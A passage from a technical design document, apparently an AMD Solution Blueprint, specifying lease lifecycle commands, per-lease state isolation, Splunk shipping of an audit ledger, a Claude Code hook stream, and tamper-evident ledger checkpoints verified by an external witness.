SELECT l.lease_id FROM leases l JOIN walk w ON w.lease_id = l.lease_id
WHERE l.campaign_id IS NOT w.root;
```

---

## 11. Classification (schema 1.2)

D2 adds meaning on the D1 identifiers. It does not rename them. It does not fill
`evidence[]` (stays `[]`). It does not emit Merkle/SNP/PCR/signatures. H0.1 may
put a software `policy_digest` on `session_start`; that is not a PCR quote and
does not bump schema. Lease lifecycle is §12.

`decision` is not a cross-plane field. Filter on `event`:

| `event` | `decision` means | Values |
|---------|------------------|--------|
| `axis.toolcall` | did AXIS run? | `allow` \| `block` |
| `axis.toolcall.admission.decision` | pre-exec policy object | `admit` \| `refuse` \| `require_approval` |
| `llm.request` | HTTP / proxy disposition | `allow` \| `unknown` \| `block` |

---

## 12. Lease lifecycle (D3)

The lease row is the runtime authority graph. D3 does not reshape `admission.*`.
A failed renew uses the existing refuse: `admission.decision=refuse`,
`reason=lease_revoked`. Store unreachable uses `audit_unavailable`, never
`lease_revoked`.

**Commands** (apply-once on `lease_commands.command_id`; not on `axis.toolcall`):
`mint`, `renew`, `authority_change`, `revoke`, `complete_drain`.

- `renew` / `authority_change` CAS on `expected_epoch`.
- `authority_change` bumps `lease_epoch`. `revoke` does not.
- Child renew succeeds only if the parent is `ACTIVE`.
- `revoke(L2)` → L2 `DRAINING`; L3 next renew refuses; new mint under L2 refuses;
  sibling L4 continues; in-flight AXIS call N is not killed.
- `complete_drain` is explicit `DRAINING` → `REVOKED`. D3 does not infer AXIS exit.
- Same `command_id` returns the first result. Same `command_id`, different parent
  → fail-closed. Same `lease_id`, different `command_id` is not mint idempotency.
- D2 `leases` rows with no command log are adopted as `mint:<lease_id>` so the
  first D3 renew replays instead of treating the row as a mint conflict.

**Owner.** A root's `principal_user`, `principal_tenant` and `principal_workspace`
are the session's identity at its mint. `principal_uid` and `principal_source`
are set only when the kernel named the user (`principal_source=kernel`, the
session door; `identity.uid` on the session's events); an asserted user leaves
both `NULL`. A child that names no user of its own inherits all three user
fields from its parent, so every lease under a door-started root carries the
uid. The authority log fixes all five (§16): a row whose owner was edited is
`state_mismatch`. The owner is enforced: a lease is resumed, completed or
minted under only by a session its owner admits (§3.3.3), else
`principal_mismatch`.

TTL, saga compensation, M3, evidence, and attestation are not D3. The two-tree
poster is D4 (`scripts/two_tree_poster.mjs`): a labelled replay file keys
`revoke` on one root; it is not a live DefenseClaw feed and does not prove
Cisco detection. Schema stays 1.2. `evidence[]` stays `[]`.

```sql
-- D4-shaped walk: four snapshot fields, no clocks
SELECT lease_id, parent_lease_id, lease_epoch, state FROM leases;
```

---

## 13. State isolation (M1)

AXIS contains **this syscall**. D3 controls **whether this authority may
continue**. M1 isolates **whether leftover state is nameable** to another
lease root.

```
AXIS = can this syscall happen?
D3   = can this authority continue?
M1   = can this state be shared?
```

D3 ensures a drained root cannot continue acting. M1 ensures the effects and
state left behind by that root cannot silently become visible to an unrelated
root.

Default durable state is the lease workspace (`$AXIS_STATE_ROOT/<lease_id>/`,
sibling of `AUDIT_DB` unless `AXIS_STATE_ROOT` is set). The connector `run`
cwd is that directory, so AXIS `{workspace}` is lease-scoped. A sibling path
such as `../L-A/memory.db` is not nameable.

Cross-lease access exists only through a declared envelope. Audience must be a
subset of the writer's cone (writer + descendants on `parent_lease_id`). There
is no `audience=everyone`. L-A cannot declare share to sibling root L-B. A
child cannot share up to its parent. Gateway-mediated undeclared share is
`admission.decision=refuse`, `reason=cross_lease_state`,
`block_reason=cross_lease_state`. Envelope rows live on the same SQLite file
as leases and events; store down stays `audit_unavailable`, never a fake
refuse.

This increment does not parse `run` argv for paths (that would be a checker).
Halo `{tmpdir}` in the AXIS yaml remains shared — durable isolation is the
lease workspace. `evidence[]` stays `[]`. Schema stays 1.2. Demo:
`scripts/state_isolation_demo.mjs`.

---

## 14. Splunk: a searchable copy of the ledger

Splunk is a copy the desk writes into, so it is not what proves the ledger was
not rewritten; the witness (§16) is. Splunk rows that match a witnessed
checkpoint are evidence of what the original rows said.

The SQLite ledger is the record. Splunk's main index (`SPLUNK_INDEX`, default
`axis`) holds a copy of it, written only by the ledger shipper below
through `shared/splunk_hec_sink.js` (the sink interface over Splunk's HTTP Event
Collector), so no command waits on Splunk. `scripts/audit_read.mjs` reads either
store with the same query.

- **As written.** The event is the HEC `event`, unchanged, with `prev_hash`
  when the ledger stamped it. The envelope adds only routing: `time` from the
  event, `source` = `ingest_source`, `host` = `identity.device_id`, and a
  sourcetype per family (`axis:toolcall`, `axis:session`, `axis:llm`,
  `axis:event`, and `axis:cc_hook` for the hook's events, §15).
- **What reaches Splunk.** Only `events` rows (their `data`). `device_samples`,
  `leases`, `authority_history`, and the other STATE tables stay in the ledger,
  as do the derived attribution columns (§10). `campaign_id` / `lease_id` still
  reach Splunk inside each `axis.toolcall` and `llm.request` `data`; per-call
  GPU use is `llm.request.gpu` (§9.2). Which further ledger data to index is
  the Splunk owner's choice.
- **Delivered means accepted.** `flush()` sends the queued events in batches.
  With a token that has indexer acknowledgement, an event counts as delivered
  once Splunk says it is indexed. Transient failures are retried; a refused
  token or index is final and turns `ok()` false.
- **Duplicates.** A batch resent after a lost acknowledgement can arrive
  twice: delivery is at-least-once, and readers deduplicate on `event_id`.
- **Reading.** `scripts/audit_read.mjs --store sqlite|splunk` answers the same
  filters (`--session`, `--trace`, `--event`, `--since`, `--limit`) with the
  same events from either store; `scripts/admission_demo.sh` checks that on
  real runs.

### The ledger's copy (`splunk/ship_ledger.mjs`)

`shared/ledger_shipper.js` sends the ledger's committed `events` rows through
the Splunk sink, each row's `data` as written, so the chain can be checked
against the ledger.

- **Catching up.** Rows go in `id` order after a watermark, the row id and
  `event_id` of the last row Splunk accepted, in `$AUDIT_DB.splunk-shipped`. It
  moves only after Splunk accepted a page (with `SPLUNK_HEC_ACK=1`, once indexed),
  so after an outage the next run resends from there. A ledger that no longer
  holds that event at that row was replaced and is refused.

## 15. The Claude Code hook stream (`claude_code.pretooluse`)

With `CLAUDE_HOOK=log`, the optional hook (`claude_code_hook/`) writes one event
per `mcp__axis__run` call to a local spool and to the hook index
(`CLAUDE_HOOK_SPLUNK_INDEX`, default `axis_cc_hook`), never to `audit.db` or the
main index. It is **not the record**: it runs in the agent's own process tree and
reports what the harness was about to send. It never decides; the connector does.
It sends through the Splunk sink (§14), with sourcetype `axis:cc_hook` and a HEC
token allowed only the hook index.

| Field | Description |
|-------|-------------|
| envelope, `identity` | as §2 and §8, with `ingest_source: "claude-code-hook"`; the identity is the connector's |
| `canonical` | always `false` |
| `harness` | `client`, `client_version`, Claude's `session_id`, `tool_use_id`, `tool_name`, `hook_event` |
| `command.argv_redacted` | the command, redacted as in §4 |
| `engine` | DefenseClaw's verdict in the `admission.engine` shape, `mode: "observe"`; `null` without DefenseClaw |

- **Join:** `harness.tool_use_id` joins the hook record to `axis.toolcall`. A
  hook record with no canonical partner means a call reached the harness but not
  the audit record, and should raise an alarm.
- **Provisional records:** the hook spools a provisional record before it asks
  DefenseClaw. One whose `engine.reason` is "the hook stopped before DefenseClaw
  answered" is a call whose hook was stopped (Claude Code can kill async hooks at
  session end).
- **Duplicates:** delivery is at-least-once, and the hook index can hold a
  provisional and a complete version of one event. Readers deduplicate on
  `event_id` and keep the complete one: a provisional version is superseded by
  any other version of the same event.

## 16. Ledger integrity: authority log, checkpoints, witness

Freeze: `LINEAGE_IDENTITY_AUTHORITY_FREEZE.md` §7 (L4 envelope, rungs 1 and 7).
Operations: `stack/witness/README.md`.

**Authority log** (`authority_log`, `shared/authority_log.js`). One hash-linked
chain of authority transitions in the frozen L4 envelope: `seq`, `type`
(`mint` root · `hop` child · `renew` epoch bump, a legacy root's first expiry
(`op: touch`) or an identity stamp (`op: stamp`) · `revoke` to DRAINING then
REVOKED · `end` to COMPLETING or COMPLETED (`op: complete`), an idle cone
joining COMPLETED (`op: join`), or EXPIRED (`op: expire`) · `admission` key
gate), `lease_id`, `parent_lease_id`, `epoch`, `state`, `spec_id`, `prev_hash`,
`payload_sha256`, plus `payload` (canonical JSON: campaign_id, envelope,
policy_digest, egress, axis, cred_ref, principal_*, expiry and `ttl_sec` on
mint/hop; grant digests on admission), `record` (the exact L4Record bytes) and
`head` (`SHA-256(prev_hash ‖ record)`). Written in the same transaction as the
STATE change. The per-call `renew` that fences an admit changes nothing and
writes nothing here. An admitted call slides its root's expiry (and its own,
for a child) and is not recorded here either: its `axis.toolcall.intent`
carries `expiry: {root_lease_id, root, lease, log_seq}`, `log_seq` being the
last `seq` before it. Publish grants are `admission` records at mint
(`grant.mint`) and apply (`grant.apply`). `shared/authority_log.vectors.json`
pins the bytes.

On first open an existing ledger's leases and grants are recorded once as the
starting snapshot (`op: adopt`, with `legacy_authority_head`, the tip of the
older `authority_history` chain). A later open whose start marker is gone, or
whose log is empty under existing leases or grants, is broken, not re-adopted;
a started ledger that has minted nothing yet is simply empty. `authority_history` is still
written for its readers; checkpoints cover `authority_log`.

**STATE vs log.** The lease authority replays the log and compares every row
it acts on (lease and parent: epoch, state, parent, campaign_id, envelope,
policy_digest, egress, axis, cred_ref, principal_*, expiry). The expiry it
expects is the latest of the log's (mint, touch) and the intents' for that
lease, ordered by `(log seq, event id)`. A row that disagrees refuses
(`block_reason=ledger_state_mismatch`). A grant row whose fixed columns or apply
outcome disagree reads as absent, so nothing publishes on it. At open,
`sink.integrity()` reports every mismatch; production refuses to start on one.

**Checkpoints** (`ledger_checkpoints`, `shared/ledger_checkpoint.js`).
`authority_log` (record bytes by seq), `events` (stored `data` by id) and
`device_samples` (stored `data` by id) are RFC 9162 Merkle trees. A checkpoint
is canonical JSON `{v, kind:"gas.ledger.checkpoint", ledger_id, seq, time,
reason, prev, logs:{authority:{size,root,head}, events:{size,root},
device_samples:{size,root}}, key_id, alg:"ecdsa-p256-sha256"}`, signed with the
TPM key (`LEDGER_SIGNER=tpm`). One per interval when anything changed, a
heartbeat when idle, and at start, stop and suspend (SIGUSR2). Each goes to the
witness with a consistency proof from the last one the witness accepted.
`merkle_tiles` / `merkle_state` cache subtree hashes; a rolling audit re-reads
rows against them. `ledger_meta.ledger_id` is the id IT enrolls.

**Witness** (`stack/witness/`). Off the desk, hashes only. It accepts a
checkpoint only from a key IT enrolled for that ledger, and only if every log
extends what it already holds. Alarms: `not_enrolled`, `unknown_key`,
`revoked_key`, `bad_signature`, `malformed`, `fork`, `prev_mismatch`,
`rollback`, `inconsistent`, `self_reported`, `silence`.

**Events** (all `axis.ledger.*`, no row content):

| Event | When |
|-------|------|
| `axis.ledger.state_mismatch` | A lease or grant row disagrees with the authority log: `lease_id` or `command_id`, `field`, `row_value`, `log_value` |
| `axis.ledger.integrity` | Start found problems: `problems[]` (row counts vs tree, checkpoint chain, rollback, fork) |
| `axis.ledger.rollback_override` | Started despite those, with `LEDGER_ROLLBACK_OVERRIDE`: `reason`, `problems[]` |
| `axis.ledger.audit_failed` | The rolling audit found a row that differs from what was checkpointed: `log`, `leaf`, `row_key`, `problem` (also self-reported to the witness; held and resent while the witness is unreachable) |
| `axis.ledger.witness_refused` | The witness refused a checkpoint: `seq`, `alarm`, `detail`. Submission stops until restart |
| `axis.ledger.witness_unreachable` | Start could not ask the witness for its latest checkpoint |
| `axis.ledger.witness_untrusted` | A witness answer was not cosigned by `LEDGER_WITNESS_PUBKEY_FILE` |
| `axis.gateway.layout` | A gateway started as a program: `layout` (`system` or `user`), `uid`, `code_root`. `user` is a run the desk user could change (`shared/gas_layout.js`) |

**Who can write it.** Under `GAS_LAYOUT=system` (the default; the installed
services) the ledger belongs to the broker's account (`gas-broker`, mode 0600
in a 0700 directory) and the code, Node and policies to root, so a process
running as the desk user cannot open or change any of it, and the gateway's
account (`gas`) reaches it only through the broker's gateway socket, whose
group holds `gas` and the broker alone. Readers get
`LEDGER_SNAPSHOT_DIR/audit.db`, a consistent copy in rollback-journal mode
written after a checkpoint at most once per `LEDGER_SNAPSHOT_INTERVAL_MS` and
after every stop. A ledger moved to a new writer (`promote_ledger.sh`, freeze
§8.6) leaves a tombstone at its old path; a sink refuses to open it and its
writer (the broker, or a gateway on its own ledger) refuses to start on it.
That writer runs the STATE check at open and the checkpoints; a gateway with
`GAS_BROKER_SOCKET` runs neither, and the broker cannot be asked by a client
to write an `axis.ledger.*` event.

What this does not cover yet: rows written since the last checkpoint that left
the desk, a live writer recording false history going forward (writer ≠ signer,
freeze rung 4), and root on the desk (the witness catches what root rewrites).

---

## Terms of Use

AMD Solution Blueprints are released under the MIT License, which governs the parts of the software and materials created by AMD. Third-party Software and Materials used within the Solution Blueprints are governed by their respective licenses.
